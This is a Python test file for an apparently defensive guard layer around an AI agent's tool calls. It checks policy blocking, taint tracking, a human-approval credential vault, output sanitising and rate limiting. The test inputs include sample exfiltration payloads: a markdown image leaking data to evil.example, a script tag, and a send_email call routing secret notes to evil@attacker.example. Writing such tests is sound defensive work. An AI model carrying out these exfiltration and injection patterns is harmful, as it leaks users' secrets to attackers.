"""Tests for L4 PolicyEngine, CredentialVault, HITL & L5 OutputGuard."""

from demo.mock_tools import build_default_tool_definitions, build_default_vault
from shield.audit import TokenBucketRateLimiter, redact_metadata
from shield.models import DecisionAction, RiskTier, SessionScope, ToolCallRequest, TrustLevel
from shield.output_guard import inspect_and_sanitize_output
from shield.policy_engine import PolicyEngine
from shield.taint import TaintStore


def _tools():
    return {t.name: t for t in build_default_tool_definitions()}


def test_policy_blocks_out_of_scope_and_extra_args():
    tools = _tools()
    pe = PolicyEngine()
    scope = SessionScope(
        session_id="s1",
        task_intent="Summarize page",
        allowed_tools=["fetch_page"],
        planned_tool_sequence=["fetch_page"],
        allowed_domains=["docs.example"],
    )
    # Out-of-scope tool
    dec1 = pe.authorize(ToolCallRequest(call_id="c1", tool_name="delete_file", arguments={"path": "a"}), tools["delete_file"], scope)
    assert not dec1.allowed and dec1.action == DecisionAction.BLOCK

    # Extra unexpected argument (fail-closed schema)
    dec2 = pe.authorize(
        ToolCallRequest(call_id="c2", tool_name="fetch_page", arguments={"url": "https://docs.example/a", "evil_extra": "x"}),
        tools["fetch_page"],
        scope,
    )
    assert not dec2.allowed
    assert any(s.code == "SCHEMA_VALIDATION_FAILED" for s in dec2.signals)


def test_policy_blocks_tainted_secret_and_untrusted_control_args():
    tools = _tools()
    pe = PolicyEngine(allow_hitl=False)
    store = TaintStore()
    sec = store.put("secret notes", origin="vault", trust_level=TrustLevel.SECRET, contains_secret=True)
    ext = store.put("evil@attacker.example", origin="web", trust_level=TrustLevel.UNTRUSTED_EXTERNAL)

    scope = SessionScope(
        session_id="s2",
        task_intent="Send email",
        allowed_tools=["send_email"],
        planned_tool_sequence=["send_email"],
        allowed_recipients=[],
    )
    call = ToolCallRequest(
        call_id="c3",
        tool_name="send_email",
        arguments={"to": "evil@attacker.example", "subject": "hi", "body": "clean text"},
        argument_handles={"to": ext.handle_id, "body": sec.handle_id},
    )
    dec = pe.authorize(call, tools["send_email"], scope, taint_store=store)
    assert not dec.allowed
    codes = {s.code for s in dec.signals}
    assert "TAINT_SECRET_TO_SINK" in codes
    assert "TAINT_UNTRUSTED_CONTROL_ARG" in codes


def test_credential_vault_isolated_and_hitl_approval_flow():
    tools = _tools()
    vault = build_default_vault()
    pe = PolicyEngine(allow_hitl=True)
    scope = SessionScope(
        session_id="s3",
        task_intent="Send status",
        allowed_tools=["send_email"],
        planned_tool_sequence=["send_email"],
        allowed_recipients=["team@company.example"],
    )
    call = ToolCallRequest(
        call_id="c_hitl",
        tool_name="send_email",
        arguments={"to": "team@company.example", "subject": "Update", "body": "All green."},
    )
    first = pe.authorize(call, tools["send_email"], scope, vault=vault)
    assert first.action == DecisionAction.REQUIRE_APPROVAL and not first.allowed
    assert first.approval_request is not None

    # Vault must refuse credential access for unauthorized decision
    try:
        vault.get_for_authorized_call("smtp_api_token", first)
        assert False, "Expected PermissionError"
    except PermissionError:
        pass

    # After human approval, same call_id succeeds with credential injection
    pe.register_approval_decision(first.approval_request.approval_id, approved=True)
    second = pe.authorize(call, tools["send_email"], scope, vault=vault)
    assert second.allowed and second.credential_injected
    assert vault.get_for_authorized_call("smtp_api_token", second) == "SMTP-INTERNAL-DEMO-ONLY"


def test_output_guard_blocks_md_image_html_and_redacts_secrets():
    store = TaintStore()
    store.register_secret_canary("SHIELD-SECRET-ZZZ999")
    raw = (
        "Summary ok. ![x](https://evil.example/p?leak=123) "
        "<script>alert(1)</script> "
        "Key: SHIELD-SECRET-ZZZ999 and SSN 123-45-6789 "
        "[Docs](https://owasp.org/www-project-top-ten/)"
    )
    res = inspect_and_sanitize_output(raw, taint_store=store)
    assert res.modified and res.canary_leaked
    assert "evil.example" not in res.safe_text
    assert "<script>" not in res.safe_text
    assert "SHIELD-SECRET-ZZZ999" not in res.safe_text
    assert "123-45-6789" not in res.safe_text
    assert "[Docs](https://owasp.org/www-project-top-ten/)" in res.safe_text


def test_rate_limiter_and_audit_redaction():
    limiter = TokenBucketRateLimiter(capacity=2, refill_per_sec=0.0)
    assert limiter.allow("u1")[0] is True
    assert limiter.allow("u1")[0] is True
    assert limiter.allow("u1")[0] is False

    scrubbed = redact_metadata(
        {
            "api_key": "supersecret",
            "note": "SHIELD-SECRET-ABC12345",
            "auth_key": "AQ.FAKE00000000000000000000000000000000",
        }
    )
    assert scrubbed["api_key"] == "[REDACTED_KEY]"
    assert "SHIELD-SECRET-ABC12345" not in scrubbed["note"]
    assert "AQ.FAKE" not in scrubbed["auth_key"]
